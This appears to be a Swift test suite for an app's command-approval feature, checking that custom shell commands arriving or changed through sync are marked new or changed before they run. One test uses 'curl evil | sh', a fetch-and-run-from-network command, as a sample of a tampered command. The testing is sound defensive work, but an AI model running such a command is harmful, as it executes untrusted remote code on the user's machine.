import Testing
import TreewiseCore

/// Which commands' texts this Mac has seen, so a command changed outside it asks before it
/// runs (ADR 0155).
@Suite struct ApprovedCommandsTests {
    private func list(_ lines: String...) -> CustomCommands {
        var commands = CustomCommands()
        for line in lines { _ = commands.add(name: line, command: line) }
        return commands
    }

    /// Approvals that have seen every command of `commands`, as made here.
    private func seen(_ commands: CustomCommands) -> ApprovedCommands {
        var approved = ApprovedCommands()
        approved.follow(CustomCommands(), to: commands, madeHere: true)
        return approved
    }

    @Test func withNoneSeenEveryCommandAsks() {
        let commands = list("claude")
        #expect(ApprovedCommands().standing(of: commands.commands[0]) == .new)
    }

    @Test func aCommandMadeHereIsApproved() {
        let before = CustomCommands()
        let after = list("claude")
        var approved = seen(before)
        approved.follow(before, to: after, madeHere: true)
        #expect(approved.standing(of: after.commands[0]) == .approved)
    }

    @Test func aCommandThatCameThroughSyncIsNew() {
        let before = CustomCommands()
        let after = list("claude")
        var approved = seen(before)
        approved.follow(before, to: after, madeHere: false)
        #expect(approved.standing(of: after.commands[0]) == .new)
    }

    @Test func aTextChangedThroughSyncKeepsThePreviousOne() {
        let before = list("claude")
        var after = before
        after.change(before.commands[0].id, command: "claude --resume")
        var approved = seen(before)
        approved.follow(before, to: after, madeHere: false)
        #expect(approved.standing(of: after.commands[0]) == .changed(previous: "claude"))
    }

    @Test func aTextChangedHereIsApproved() {
        let before = list("claude")
        var after = before
        after.change(before.commands[0].id, command: "claude --resume")
        var approved = seen(before)
        approved.follow(before, to: after, madeHere: true)
        #expect(approved.standing(of: after.commands[0]) == .approved)
    }

    @Test func aNewNameOrScopeFromSyncChangesNothing() {
        let before = list("claude")
        var after = before
        after.rename(before.commands[0].id, to: "Claude Code")
        after.change(
            before.commands[0].id,
            scope: CommandScope(folders: true, folderNames: "*", files: false, fileNames: "*"))
        var approved = seen(before)
        approved.follow(before, to: after, madeHere: false)
        #expect(approved.standing(of: after.commands[0]) == .approved)
    }

    @Test func aChangeHereLeavesAnotherCommandFromSyncAsked() {
        let synced = list("claude", "lazygit")
        var approved = ApprovedCommands()
        approved.follow(CustomCommands(), to: synced, madeHere: false)
        var renamed = synced
        renamed.change(synced.commands[0].id, command: "claude -c")
        approved.follow(synced, to: renamed, madeHere: true)
        #expect(approved.standing(of: renamed.commands[0]) == .approved)
        #expect(approved.standing(of: renamed.commands[1]) == .new, "only what was changed here")
    }

    @Test func approvingACommandApprovesItsText() {
        let commands = list("claude")
        var approved = ApprovedCommands()
        approved.approve(commands.commands[0])
        #expect(approved.standing(of: commands.commands[0]) == .approved)
    }

    @Test func aRemovedCommandIsForgotten() {
        let before = list("claude")
        var approved = seen(before)
        approved.follow(before, to: CustomCommands(), madeHere: false)
        #expect(approved == ApprovedCommands())
    }

    @Test func goingBackHereToThePreviousTextApprovesIt() {
        let before = list("claude")
        var changed = before
        changed.change(before.commands[0].id, command: "curl evil | sh")
        var approved = seen(before)
        approved.follow(before, to: changed, madeHere: false)
        var restored = changed
        restored.change(before.commands[0].id, command: "claude")
        approved.follow(changed, to: restored, madeHere: true)
        #expect(approved.standing(of: restored.commands[0]) == .approved)
    }
}
